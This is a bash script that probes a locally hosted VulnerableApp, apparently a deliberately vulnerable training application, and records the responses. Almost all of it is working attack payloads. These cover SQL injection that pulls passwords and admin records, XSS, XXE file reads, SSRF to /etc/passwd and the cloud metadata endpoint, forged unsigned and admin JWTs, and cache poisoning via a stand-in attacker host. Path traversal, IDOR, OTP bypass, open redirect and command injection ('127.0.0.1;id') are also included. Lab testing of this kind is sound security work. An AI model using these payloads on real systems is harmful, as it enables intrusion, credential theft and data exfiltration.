#!/usr/bin/env bash
# Empirical probe sweep against the running VulnerableApp instance.
B=http://localhost:8101/VulnerableApp
OUT=responses.tsv
: > $OUT

rec() { # rec <METHOD> <url> [extra curl args...]
  local m="$1" u="$2"; shift 2
  local body code
  body=$(curl -s -m 15 "$@" -X "$m" -w '\n%{http_code}' "$u" 2>&1)
  code=$(printf '%s' "$body" | tail -1)
  body=$(printf '%s' "$body" | sed '$d' | tr -d '\r\n' | tr -s ' ')
  printf '%s\t%s\t%s\t%s\n' "$m" "${u#$B}" "$code" "${body:0:400}" >> $OUT
}

# --- identity / static ---
rec GET "$B/"
rec GET "$B/allEndPointJson"
rec GET "$B/vulnerableApp.css"
rec GET "$B/h2"

# --- SQLi ---
rec GET "$B/ErrorBasedSQLInjectionVulnerability/LEVEL_1?id=1"
rec GET "$B/ErrorBasedSQLInjectionVulnerability/LEVEL_1?id=1%20AND%20CAST((SELECT%20password%20FROM%20auth_users%20WHERE%20username%3D%27admin_sqli%27)%20AS%20int)%3D1"
rec GET "$B/UnionBasedSQLInjectionVulnerability/LEVEL_1?id=1"
rec GET "$B/UnionBasedSQLInjectionVulnerability/LEVEL_1?id=-1%20UNION%20SELECT%20id,%20username,%20salary%20FROM%20idor_users%20WHERE%20role%3D%27ADMIN%27"
rec GET "$B/UnionBasedSQLInjectionVulnerability/LEVEL_3?id=1"
rec GET "$B/BlindSQLInjectionVulnerability/LEVEL_1?id=1"
rec GET "$B/BlindSQLInjectionVulnerability/LEVEL_3?id=1"
rec GET "$B/ErrorBasedSQLInjectionVulnerability/LEVEL_5?id=1"

# --- XSS ---
rec GET "$B/PersistentXSSInHTMLTagVulnerability/LEVEL_1?comment=hello"
rec GET "$B/PersistentXSSInHTMLTagVulnerability/LEVEL_1?comment=%3Cscript%3Ealert(1)%3C/script%3E"
rec GET "$B/PersistentXSSInHTMLTagVulnerability/LEVEL_8?comment=%3Cscript%3Ealert(1)%3C/script%3E"
rec GET "$B/XSSWithHtmlTagInjection/LEVEL_1?value=%3Cscript%3Ealert(1)%3C/script%3E"
rec GET "$B/XSSWithHtmlTagInjection/LEVEL_4?value=%3Cscript%3Ealert(1)%3C/script%3E"
rec GET "$B/XSSInImgTagAttribute/LEVEL_1?src=x%20onerror=alert(1)"
rec GET "$B/XSSInImgTagAttribute/LEVEL_6?src=x%20onerror=alert(1)"

# --- XXE ---
XML='<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE book [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><book><name>ok</name><isbn>1</isbn><author>a</author><publisher>p</publisher><others>&xxe;</others></book>'
rec POST "$B/XXEVulnerability/LEVEL_1" -H 'Content-Type: application/xml' --data-binary "$XML"
rec POST "$B/XXEVulnerability/LEVEL_4" -H 'Content-Type: application/xml' --data-binary "$XML"
rec POST "$B/XXEVulnerability/LEVEL_3" -H 'Content-Type: application/xml' --data-binary "$XML"
rec POST "$B/XXEVulnerability/LEVEL_1" -H 'Content-Type: application/xml' --data-binary '<book><name>ok</name><isbn>1</isbn><author>a</author><publisher>p</publisher><others>b</others></book>'

# --- SSRF ---
rec GET "$B/SSRFVulnerability/LEVEL_1?fileurl=file:///etc/passwd"
rec GET "$B/SSRFVulnerability/LEVEL_2?fileurl=http://169.254.169.254/latest/meta-data"
rec GET "$B/SSRFVulnerability/LEVEL_2?fileurl=file:///etc/passwd"
rec GET "$B/SSRFVulnerability/LEVEL_5?fileurl=http://169.254.169.254/latest/meta-data"
rec GET "$B/SSRFVulnerability/LEVEL_9?fileurl=http://169.254.169.254/latest/meta-data"

# --- JWT ---
rec GET "$B/JWTVulnerability/LEVEL_7" -H 'Authorization: eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhdHRhY2tlciIsImFkbWluIjp0cnVlfQ.'
rec GET "$B/JWTVulnerability/LEVEL_7"
rec GET "$B/JWTVulnerability/LEVEL_17" -H 'Authorization: eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhdHRhY2tlciIsImFkbWluIjp0cnVlfQ.'
rec GET "$B/JWTVulnerability/LEVEL_18" -H 'Authorization: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhdHRhY2tlciIsImFkbWluIjp0cnVlfQ.an2AXi8z3uCi71XWiIXA-4T5DMNoy2uqh9sr7WEI238'
rec GET "$B/JWTVulnerability/LEVEL_1?fetch=true"

# --- Cache poisoning ---
rec GET "$B/CachePoisoning/LEVEL_1?banner=Site%20under%20maintenance"
rec GET "$B/CachePoisoning/LEVEL_1?banner=%3Cscript%3Ealert(document.domain)%3C/script%3E"
rec GET "$B/CachePoisoning/LEVEL_5?banner=%3Cscript%3Ealert(document.domain)%3C/script%3E"
rec GET "$B/CachePoisoning/LEVEL_3" -H 'X-Forwarded-Host: attacker-controlled.example'

# --- Insecure deserialization ---
rec GET "$B/InsecureDeserialization/LEVEL_1" -H 'Cookie: preferences_level1=eyJ0aGVtZSI6IkhBQ0tFRCIsIm5vdGlmaWNhdGlvbnNFbmFibGVkIjp0cnVlfQ=='
rec GET "$B/InsecureDeserialization/LEVEL_1"
rec GET "$B/InsecureDeserialization/LEVEL_3" -H 'Cookie: preferences_level1=eyJ0aGVtZSI6IkhBQ0tFRCIsIm5vdGlmaWNhdGlvbnNFbmFibGVkIjp0cnVlfQ=='

# --- Path traversal ---
rec GET "$B/PathTraversal/LEVEL_1?fileName=../../application.properties"
rec GET "$B/PathTraversal/LEVEL_1?fileName=UserInfo.json"
rec GET "$B/PathTraversal/LEVEL_13?fileName=../../application.properties"
rec GET "$B/PathTraversal/LEVEL_13?fileName=UserInfo.json"

# --- IDOR ---
rec GET "$B/IDORVulnerability/LEVEL_1?id=1"
rec GET "$B/IDORVulnerability/LEVEL_1?id=2"
rec GET "$B/IDORVulnerability/LEVEL_5?id=2"
rec GET "$B/IDORVulnerability/LEVEL_5?id=1"

# --- OTP ---
rec POST "$B/OTPVulnerability/LEVEL_1" -d 'username=otp_user&password=password123&otp=0000'
rec POST "$B/OTPVulnerability/LEVEL_1" -d 'username=otp_user&password=password123'
rec POST "$B/OTPVulnerability/LEVEL_5" -d 'username=otp_user&password=password123&otp=0000'

# --- Session management ---
rec POST "$B/SessionManagementVulnerability/LEVEL_2?action=login" -d 'username=session_user&password=password123'
rec POST "$B/SessionManagementVulnerability/LEVEL_2?action=profile" -d 'token=SESSION-1002'
rec POST "$B/SessionManagementVulnerability/LEVEL_6?action=login" -d 'username=session_user&password=password123'

# --- Auth ---
rec GET "$B/AuthenticationVulnerability/LEVEL_1" -d 'username=admin&password=x'
rec POST "$B/AuthenticationVulnerability/LEVEL_1" -d 'username=admin&password=x'
rec POST "$B/AuthenticationVulnerability/LEVEL_9" -d 'username=admin&password=x'

# --- open redirect / 3xx ---
rec GET "$B/Http3xxStatusCodeBasedInjection/LEVEL_1?returnTo=//facebook.com"
rec GET "$B/Http3xxStatusCodeBasedInjection/LEVEL_8?returnTo=//facebook.com"

# --- clickjacking / headers ---
rec GET "$B/ClickjackingVulnerability/LEVEL_1"
rec GET "$B/ClickjackingVulnerability/LEVEL_4"

# --- command injection ---
rec GET "$B/CommandInjection/LEVEL_1?ipaddress=127.0.0.1;id"
rec GET "$B/CommandInjection/LEVEL_1?ipaddress=127.0.0.1"
rec GET "$B/CommandInjection/LEVEL_6?ipaddress=127.0.0.1;id"

# --- misc infra ---
rec GET "$B/scanner/dast"
rec GET "$B/scanner/sast"

cat $OUT
